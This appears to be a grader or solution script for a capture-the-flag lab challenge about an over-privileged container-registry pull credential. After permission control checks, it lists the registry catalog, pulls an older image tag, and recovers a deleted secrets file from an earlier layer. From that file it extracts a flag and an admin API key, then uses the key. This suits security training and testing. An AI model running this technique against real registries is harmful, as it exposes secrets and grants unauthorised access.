#!/bin/bash
# Challenge 8, One Registry (F11). The agent installation bundle carries a pull
# credential meant for agent/* images. There is one registry for everything,
# and the credential pulls every repository, including the cell's own images.
# cell/api:1.8 added app/seed/hoppa.env in one layer and deleted it in the next.
. "$(dirname "$0")/../lib.sh"
REG=${REGISTRY:-http://registry:5000}
OCI='Accept: application/vnd.oci.image.manifest.v1+json, application/vnd.docker.distribution.manifest.v2+json'
PULL="agent-pull:$REGISTRY_PULL_PASSWORD"
SCAN="scanner:$REGISTRY_SCAN_PASSWORD"

rreq() { # METHOD PATH [user:pass]
	local auth=()
	[ -n "${3:-}" ] && auth=(-u "$3")
	STATUS=$(curl -s -o "$_BODYFILE" -w '%{http_code}' -X "$1" -H "$OCI" "${auth[@]}" --max-time 15 "$REG$2")
	BODY=$(cat "$_BODYFILE")
}

# find_file IMAGE TAG PATH USER: prints "<layer index> <content>" for every layer holding PATH
find_file() {
	python3 - "$REG" "$1" "$2" "$3" "$4" <<'PY'
import gzip, io, sys, tarfile, httpx
reg, repo, tag, path, cred = sys.argv[1:]
auth = tuple(cred.split(":", 1))
accept = "application/vnd.oci.image.manifest.v1+json, application/vnd.docker.distribution.manifest.v2+json"
with httpx.Client(auth=auth, timeout=20) as c:
    m = c.get(f"{reg}/v2/{repo}/manifests/{tag}", headers={"Accept": accept})
    m.raise_for_status()
    for i, layer in enumerate(m.json()["layers"]):
        blob = c.get(f"{reg}/v2/{repo}/blobs/{layer['digest']}").content
        with tarfile.open(fileobj=io.BytesIO(gzip.decompress(blob))) as t:
            for member in t.getmembers():
                name = member.name.removeprefix("./")
                if name == path and member.isfile():
                    print(i, t.extractfile(member).read().decode().replace("\n", " | "))
                elif name == path.rsplit("/", 1)[0] + "/.wh." + path.rsplit("/", 1)[1]:
                    print(i, "<deleted>")
PY
}

# Control: what the credential is for, and what it cannot do.
rreq GET /v2/agent/agent/manifests/1.9 "$PULL"
check_status 200 "the bundle credential pulls the agent image"
rreq PUT /v2/agent/agent/manifests/evil "$PULL"
check_status 401 "it cannot push"
rreq GET /v2/cell/api/manifests/1.8 "$SCAN"
check_status 401 "the scanner account cannot read the old cell/api tag"
rreq GET /v2/_catalog
check_status 401 "the catalog is not public"
check_eq "$(find_file cell/api 1.9 app/seed/hoppa.env "$PULL")" "" "the current cell/api image has no seed file"

# Exploit: the same credential lists and pulls everything.
rreq GET /v2/_catalog "$PULL"
check_status 200 "the bundle credential lists the registry's catalog"
check_jq '.repositories | index("cell/api") != null' true "the catalog includes the cell's images"
rreq GET /v2/cell/api/tags/list "$PULL"
check_jq '.tags | index("1.8") != null' true "cell/api has an older tag 1.8"
found=$(find_file cell/api 1.8 app/seed/hoppa.env "$PULL")
BODY=$found
check_contains "<deleted>" "a later layer deletes app/seed/hoppa.env"
check_contains "$FLAG_08" "an earlier layer still holds it, with the flag"
check_contains "ADMIN_API_KEY=$ADMIN_API_KEY" "and the Admin key for challenge 9"
req GET /api/v1/workspaces/hr/connections "$ADMIN_API_KEY"
check_status 200 "the Admin key works on the API"

summary
